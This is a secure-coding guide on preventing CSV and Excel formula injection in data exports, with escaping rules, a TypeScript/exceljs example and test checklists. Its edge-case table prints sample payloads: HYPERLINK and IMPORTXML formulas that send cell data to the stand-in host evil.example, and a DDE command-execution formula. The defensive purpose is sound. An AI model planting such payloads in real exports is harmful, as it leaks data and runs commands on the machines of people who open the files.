# CSV and Excel formula injection

- **Situation:** exporting customers, orders, reviews or tickets to CSV or Excel, "a customer name ran a formula in Excel", a pentest finding about CSV injection, `=HYPERLINK` or `=IMPORTXML` in user text, the escape apostrophe breaking phone numbers or negative amounts, re-importing our own export.
- **Skip when:** nothing user-typed ever reaches a spreadsheet file. The import and export pipeline itself (jobs, preview, BOM, chunking): `backend/files/import-export.md`, whose `SafeCell` and `CsvCell` this file refines (same names and shapes, wider trigger set); very large exports: `backend/reporting/large-exports.md`.
- **Decision:** escape at export time, never at input: in CSV every text cell whose first non-space character is a formula trigger gets a leading `'`, while numeric columns are written as plain numbers only when they match a strict number pattern; files meant for people to open are XLSX with typed cells, where text is never evaluated; and our importer undoes exactly our own escape. The column formats are defaults when the project has none; escaping every user-influenced text cell stays absolute.

## Levels

| Level | Pick when |
|---|---|
| Minimum | Any CSV or Excel export containing text a user or customer typed |
| Standard | Production exports opened by staff: typed XLSX, numeric columns by schema, round-trip safe imports |
| Advanced | Exports shared with third parties or opened in Google Sheets by default: XLSX only, signed downloads, audit of who exported |

## Rules

### Minimum — always, never cut

- Trigger characters: `=`, `+`, `-`, `@`, tab, carriage return, line feed, and the full-width `＝`, `＋`, `－`, `＠`. A text cell whose first character, or first character after leading spaces (or after apostrophes, so our own escape round-trips), is one of them is written as `'` + value by `SafeCell`.
- Escape every user-influenced text cell: names, addresses, notes, product titles, review text, ticket subjects, file names, custom field labels used as headers, and values that came from other tenants or integrations.
- Escape at export, store the raw value. Changing stored data on input corrupts names and breaks search.
- Escape after formatting: a value formatted for display (`"-150.50 ج.م"`) in a text column is escaped like any other text.
- CSV cells are `CsvCell(Value)`: `SafeCell` first, then quoted with inner quotes doubled, so a newline or comma inside a value cannot start a new cell that escapes the check.
- Numeric columns (amounts, quantities) are declared numeric in the export schema and written unescaped only when they match `^-?\d{1,15}(\.\d{1,4})?$`; anything else in a numeric column is a bug, written escaped as text and logged.

### Standard — adds

- Exports meant for people to open in Excel are XLSX written with typed cells: text as string cells (never evaluated), amounts as numbers with a number format, dates as dates in the tenant zone. In XLSX no apostrophe is needed, so phones like `+201001234567` show as typed.
- CSV stays for machine consumers; its consumers are told cells may begin with `'`.
- The importer reverses only our own escape: one leading `'` is removed when what follows (after optional apostrophes and spaces) starts with a trigger character; `'Ahmed` stays as typed, and a value typed as `'=x` exports as `''=x` and comes back as `'=x`.
- One `ExportColumn` list per export (name, kind `Text` | `Number` | `Date`), shared by CSV and XLSX writers, so a new column cannot skip escaping.

### Advanced — adds

- Exports for outside parties are XLSX only; download links are short-lived and logged per user (`backend/files/signed-urls-storage.md`).
- A nightly test exports a fixture with every trigger payload and checks both writers.

## Edge cases

| Case | Expected behaviour |
|---|---|
| Customer name `=HYPERLINK("https://evil.example/?d="&B2,"Click")` exported to CSV | Cell is `"'=HYPERLINK(""https://evil.example/?d=""&B2,""Click"")"`; Excel shows text, no link |
| Review text `=cmd|' /C calc'!A0` (DDE) | Escaped to text in CSV; a string cell in XLSX; nothing runs |
| Review text `=IMPORTXML(CONCAT("https://evil.example/?",A2),"//a")` opened in Google Sheets | Escaped; Sheets shows text and makes no request |
| Note `   =1+1` with leading spaces, or full-width `＝1+1` | Escaped like `=1+1` |
| Amount `-15050` minor units in a numeric column | Written as `-150.50` unescaped in CSV, as a number cell in XLSX |
| Text column value `-5 items left` | Escaped: `'-5 items left` |
| Phone `+201001234567` in a CSV text column | `'+201001234567` in CSV; plain `+201001234567` string cell in XLSX |
| Our own CSV re-imported | `'=SUM(A1)` becomes `=SUM(A1)` as stored text; `'Ahmed` stays `'Ahmed`; a stored `'=x` survives the round trip |
| Cross-tenant: user of tenant A opens tenant B's export download id | `404`; exports are looked up by `(TenantId, Id)` |
| Data at 100×: 1M-row export | Streaming writer in a job; escaping is one regex test per cell; memory stays flat |
| Twice / parallel: the same export requested twice at once | Deduplicated by the export job's key (`backend/reporting/large-exports.md`); escaping is pure, so any file produced is identical |

## Example — Standard, Bun + exceljs

```ts
const FORMULA_START = /^'*\s*[=+\-@\t\r\n＝＋－＠]/
const STRICT_NUMBER = /^-?\d{1,15}(\.\d{1,4})?$/
const OUR_ESCAPE = /^'(?='*\s*[=+\-@\t\r\n＝＋－＠])/

export type TExportColumn<T> = { Header: string; Kind: "Text" | "Number"; Get: (Row: T) => string }

export const SafeCell = (Value: string) => (FORMULA_START.test(Value) ? `'${Value}` : Value)
export const CsvCell = (Value: string) => `"${SafeCell(Value).replaceAll('"', '""')}"`

export function CsvValue(Kind: "Text" | "Number", Value: string) {
  if (Kind === "Number" && STRICT_NUMBER.test(Value)) return Value
  if (Kind === "Number") Logger.warn({ Kind }, "non-numeric value in numeric export column")
  return CsvCell(Value)
}

export async function WriteXlsx<T>(Out: NodeJS.WritableStream, Columns: TExportColumn<T>[], Rows: AsyncIterable<T>) {
  const Book = new ExcelJS.stream.xlsx.WorkbookWriter({ stream: Out, useSharedStrings: false })
  const Sheet = Book.addWorksheet("Export")
  Sheet.addRow(Columns.map((C) => C.Header)).commit()
  for await (const Row of Rows) {
    Sheet.addRow(Columns.map((C) => {
      const Value = C.Get(Row)
      return C.Kind === "Number" && STRICT_NUMBER.test(Value) ? Number(Value) : Value
    })).commit()
  }
  Sheet.commit()
  await Book.commit()
}

export const UnescapeImported = (Value: string) => Value.replace(OUR_ESCAPE, "")
```

exceljs writes a plain string as a text cell and creates a formula only from a `{ formula }` value, so XLSX text needs no apostrophe (checked on exceljs 4.4: `=1+1` is written as a value with no `<f>` element). `Number(Value)` is safe here because the strict pattern caps the digits; amounts converted from minor units (`backend/data/money.md`) arrive as decimal strings. Header labels typed by tenants pass through `CsvCell` in the CSV writer.

Other stacks: Python `openpyxl` writes strings as text unless the value starts with `=` (it then stores a formula), so escape there too; PHP `PhpSpreadsheet` needs `setCellValueExplicit(..., DataType::TYPE_STRING)`; SheetJS `aoa_to_sheet` stores strings as text, but CSV output from any library needs `SafeCell`.

## Verify

- [ ] `[M]` Export a fixture with `=1+1`, `+1`, `-1+1`, `@SUM(1)`, `\t=1`, `  =1`, `＝1` in a name: every cell opens as text in Excel and LibreOffice.
- [ ] `[M]` Amounts in a numeric column open as numbers and sum correctly.
- [ ] `[S]` The XLSX export shows `+201001234567` without an apostrophe and `=1+1` as text.
- [ ] `[S]` Exporting then importing the fixture leaves stored values unchanged.
- [ ] `[A]` The nightly payload export test passes for both writers.

## Pitfalls

- **Escaping on input** → names saved as `'-Ahmed`, search breaks → escape on export only.
- **Escaping every cell including amounts** → numbers become text, totals break → typed numeric columns with a strict pattern.
- **Checking only the first character** → `  =1+1` and `＝1+1` pass in some spreadsheet apps → trim-aware and full-width triggers.

## Related

`backend/files/import-export.md` · `backend/reporting/large-exports.md` · `backend/files/signed-urls-storage.md` · `security/admin-panel-hardening.md` · `backend/data/money.md`
